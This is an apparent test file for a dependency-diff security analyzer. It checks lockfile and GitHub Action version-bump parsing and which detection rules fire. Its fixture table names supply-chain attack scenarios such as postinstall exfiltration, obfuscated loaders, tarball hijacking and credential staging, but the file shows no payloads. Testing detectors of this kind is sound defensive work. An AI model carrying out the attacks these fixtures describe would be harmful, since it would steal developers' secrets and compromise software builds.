    expect(lockfileBumps(pnpm).map((b) => [b.name, b.from, b.to])).toEqual([["ms", "2.1.2", "2.1.3"]]);
  });

  test("tracks every package-lock instance by full key and records integrity", () => {
    const diff = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ -1,8 +1,8 @@",
      '     "node_modules/ms": {',
      '-      "version": "2.1.2",',
      '+      "version": "2.1.3",',
      '+      "integrity": "sha512-top"',
      "     },",
      '     "node_modules/debug/node_modules/ms": {',
      '-      "version": "2.0.0",',
      '+      "version": "2.1.1",',
      "     },",
      "",
    ].join("\n");
    const bumps = lockfileBumps(parseUnifiedDiff(diff)[0]!);
    expect(bumps.map((b) => [b.name, b.from, b.to, b.integrity])).toEqual([
      ["ms", "2.1.2", "2.1.3", "sha512-top"],
      ["ms", "2.0.0", "2.1.1", null],
    ]);
  });

  test("keeps npm v1 nested copies of a package distinct", () => {
    const diff = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ -1,14 +1,14 @@",
      '    "debug": {',
      '      "version": "4.3.4",',
      '      "dependencies": {',
      '        "ms": {',
      '-          "version": "2.1.2",',
      '+          "version": "2.1.3",',
      "        }",
      "      }",
      "    },",
      '    "send": {',
      '      "dependencies": {',
      '        "ms": {',
      '-          "version": "2.0.0",',
      '+          "version": "2.1.1",',
      "",
    ].join("\n");
    const bumps = lockfileBumps(parseUnifiedDiff(diff)[0]!);
    expect(bumps.map((b) => [b.name, b.from, b.to])).toEqual([
      ["ms", "2.1.2", "2.1.3"],
      ["ms", "2.0.0", "2.1.1"],
    ]);
  });

  test("pairs pnpm locators one to one and ignores unchanged neighbors", () => {
    const diff = [
      "--- a/pnpm-lock.yaml",
      "+++ b/pnpm-lock.yaml",
      "@@ -1,7 +1,7 @@",
      "  ms@2.0.0:",
      "    resolution: {integrity: sha512-keep}",
      "",
      "-  ms@2.1.2:",
      "-    resolution: {integrity: sha512-old}",
      "+  ms@2.1.3:",
      "+    resolution: {integrity: sha512-new}",
      "",
      "  nanoid@3.3.8:",
      "",
    ].join("\n");
    const file = parseUnifiedDiff(diff)[0]!;
    expect(lockfileBumps(file).map((b) => [b.name, b.from, b.to, b.fromIntegrity, b.integrity])).toEqual([
      ["ms", "2.1.2", "2.1.3", "sha512-old", "sha512-new"],
    ]);
    // pnpm lockfiles always floor at review. The bump itself is still extracted for package diffs.
    const pnpmFloor: Array<[RuleId, string]> = [["SC018", "review"]];
    expect(rules(diff)).toEqual(pnpmFloor);
    const withImporter = [
      "--- a/pnpm-lock.yaml",
      "+++ b/pnpm-lock.yaml",
      "@@ AUTO @@",
      "  .:",
      "    dependencies:",
      "      ms:",
      "-        specifier: ^2.1.2",
      "-        version: 2.1.2",
      "+        specifier: ^2.1.3",
      "+        version: 2.1.3",
      "",
      " packages:",
      "",
      "-  ms@2.1.2:",
      "-    resolution: {integrity: sha512-old}",
      "+  ms@2.1.3:",
      "+    resolution: {integrity: sha512-new}",
      "",
    ].join("\n");
    expect(rules(autoHunks(withImporter))).toEqual(pnpmFloor);
    expect(rules(autoHunks(withImporter.replace("+        version: 2.1.3", "+        version: 9.9.9")))).toEqual([...pnpmFloor, ["SC018", "review"]]);
    const ambiguous = diff.replace("+  ms@2.1.3:", "+  ms@2.1.3:\n+  ms@2.1.4:").replace("@@ -1,7 +1,7 @@", "@@ -1,7 +1,8 @@");
    expect(rules(ambiguous)).toEqual([...pnpmFloor, ["SC018", "review"]]);
  });

  test("pairs a Yarn Classic selector change as one version bump", () => {
    const diff = autoHunks(
      [
        "--- a/yarn.lock",
        "+++ b/yarn.lock",
        "@@ AUTO @@",
        "-ms@^2.1.2:",
        '-  version "2.1.2"',
        '-  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.2.tgz#abc"',
        "-  integrity sha512-old",
        "+ms@^2.1.3:",
        '+  version "2.1.3"',
        '+  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.3.tgz#def"',
        "+  integrity sha512-new",
        "",
      ].join("\n"),
    );
    expect(lockfileBumps(parseUnifiedDiff(diff)[0]!).map((b) => [b.name, b.from, b.to, b.fromIntegrity, b.integrity])).toEqual([
      ["ms", "2.1.2", "2.1.3", "sha512-old", "sha512-new"],
    ]);
    expect(rules(diff)).toEqual([]);
    const grouped = diff.replace("+ms@^2.1.3:", '+"ms@^2.1.1", "ms@^2.1.3":');
    expect(rules(grouped)).toContainEqual(["SC015", "review"]);
    const unsatisfied = diff.replace("+ms@^2.1.3:", "+ms@^3.0.0:");
    expect(rules(unsatisfied)).toContainEqual(["SC015", "review"]);
  });

  test.each(["real-pkg", "@scope/real-pkg"])("pairs Yarn Classic alias ranges for %s in hunk fallback", (target) => {
    const lines = (v: string, header = `"local-alias@npm:${target}@^${v}"`, pkg: string = target) => [
      `${header}:`,
      `  version "${v}"`,
      `  resolved "https://registry.yarnpkg.com/${pkg}/-/${pkg.split("/").at(-1)}-${v}.tgz#abc"`,
    ];
    const before = lines("1.0.0");
    const diff = fileDiff("yarn.lock", before, lines("1.0.1"));
    expect(lockfileBumps(parseUnifiedDiff(diff)[0]!).map((b) => [b.name, b.from, b.to])).toEqual([[target, "1.0.0", "1.0.1"]]);
    expect(rules(diff)).toEqual([]);
    const matched = `"local-alias@npm:${target}@^1.0.1", "${target}@~1.0.1"`;
    expect(rules(fileDiff("yarn.lock", before, lines("1.0.1", matched)))).toEqual([["SC015", "review"]]);
    const mixed = `"local-alias@npm:${target}@^1.0.1", "another-alias@npm:other-pkg@^1.0.1"`;
    const mixedRules = rules(fileDiff("yarn.lock", before, lines("1.0.1", mixed)));
    expect(mixedRules).toContainEqual(["SC009", "deny"]);
    expect(mixedRules).toContainEqual(["SC018", "review"]);
    expect(rules(fileDiff("yarn.lock", before, lines("1.0.1", undefined, "other-pkg")))).toContainEqual(["SC009", "deny"]);
  });

  test("root entry changes reconcile or route to review", () => {
    const root = (body: string[]) =>
      autoHunks(["--- a/package-lock.json", "+++ b/package-lock.json", "@@ AUTO @@", '    "": {', ...body, ""].join("\n"));
    expect(rules(root(['-      "version": "1.0.0",', '+      "version": "1.0.1",']))).toEqual([
      ["SC018", "review"],
      ["SC018", "review"],
    ]);
    expect(rules(root(['       "dependencies": {', '+        "left-pad": "^1.3.0",']))).toEqual([["SC018", "review"]]);
    expect(rules(root(['+      "devDependencies": {', '+        "ms": "^2.1.3"', "+      },"]))).toContainEqual(["SC018", "review"]);
  });

  test("bun workspace ranges reconcile against tuple bumps", () => {
    const diff = autoHunks(
      [
        "--- a/bun.lock",
        "+++ b/bun.lock",
        "@@ AUTO @@",
        '   "workspaces": {',
        '     "": {',
        '       "dependencies": {',
        '-        "ms": "^2.1.2",',
        '+        "ms": "^2.1.3",',
        "       },",
        "     },",
        "   },",
        '   "packages": {',
        '-    "ms": ["ms@2.1.2", "", {}, "sha512-a"],',
        '+    "ms": ["ms@2.1.3", "", {}, "sha512-b"],',
        "",
      ].join("\n"),
    );
    expect(rules(diff)).toEqual([]);
    expect(rules(diff.replace('+        "ms": "^2.1.3",', '+        "evil": "^1.0.0",'))).toEqual([["SC018", "review"]]);
  });

  test("never reports a Yarn Berry cache checksum as npm integrity", () => {
    const diff = [
      "--- a/yarn.lock",
      "+++ b/yarn.lock",
      "@@ -1,4 +1,4 @@",
      ' "ms@npm:^2.1.1":',
      '-  version: 2.1.2',
      '+  version: 2.1.3',
      '-  checksum: 10c0/aaa',
      '+  checksum: 10c0/bbb',
      "",
    ].join("\n");
    expect(lockfileBumps(parseUnifiedDiff(diff)[0]!).map((b) => [b.name, b.from, b.to, b.fromIntegrity, b.integrity])).toEqual([
      ["ms", "2.1.2", "2.1.3", null, null],
    ]);
  });

  test("records GitHub Action SHA bumps using version comments", () => {
    const report = analyzeDiff(
      parseUnifiedDiff(
        fileDiff(".github/workflows/ci.yml", [`      - uses: actions/checkout@${SHA_A} # v4.2.1`], [`      - uses: actions/checkout@${SHA_B} # v4.2.2`]),
      ),
    );
    expect(report.bumps).toEqual([
      {
        ecosystem: "github-actions",
        source: "workflow",
        name: "actions/checkout",
        from: SHA_A,
        to: SHA_B,
        kind: "patch",
        file: ".github/workflows/ci.yml",
        fromLabel: "v4.2.1",
        toLabel: "v4.2.2",
      },
    ]);
  });
});

describe("fixture set", () => {
  const expected: Record<string, RuleId[]> = {
    "npm-patch-ms": [],
    "npm-patch-semver": [],
    "action-sha-bump-checkout": [],
    "action-sha-bump-setup-node": [],
    "renovate-lock-maintenance": [],
    "npm-major-chalk": ["SC012"],
    "postinstall-exfil": ["SC002", "SC001", "SC013", "SC013"],
    "workflow-permissions-widened": ["SC004", "SC004", "SC004", "SC004", "SC020"],
    "unexpected-telemetry": [],
    "obfuscated-loader": ["SC007"],
    "action-tag-unpinned": ["SC003"],
    "lockfile-tarball-hijack": ["SC009", "SC020"],
    "pull-request-target": ["SC005"],
    "env-credential-staging": ["SC013", "SC013", "SC013"],
  };

  for (const fixture of loadFixtures()) {
    test(`${fixture.id} fires exactly the expected rules`, () => {
      const report = analyzeDiff(
        [
          ...fixture.diffTexts.flatMap((d) => parseUnifiedDiff(d, "pr")),
          ...fixture.packageDiffTexts.flatMap((d) => parseUnifiedDiff(d, "package")),
          ...fixture.actionDiffTexts.flatMap((d) => parseUnifiedDiff(d, "package")),
        ],
        { actionEvidence: fixture.actionEvidence ?? null },
      );
      expect(report.findings.map((f) => f.rule)).toEqual(expected[fixture.id] ?? ["missing expectation" as RuleId]);
    });
  }
});
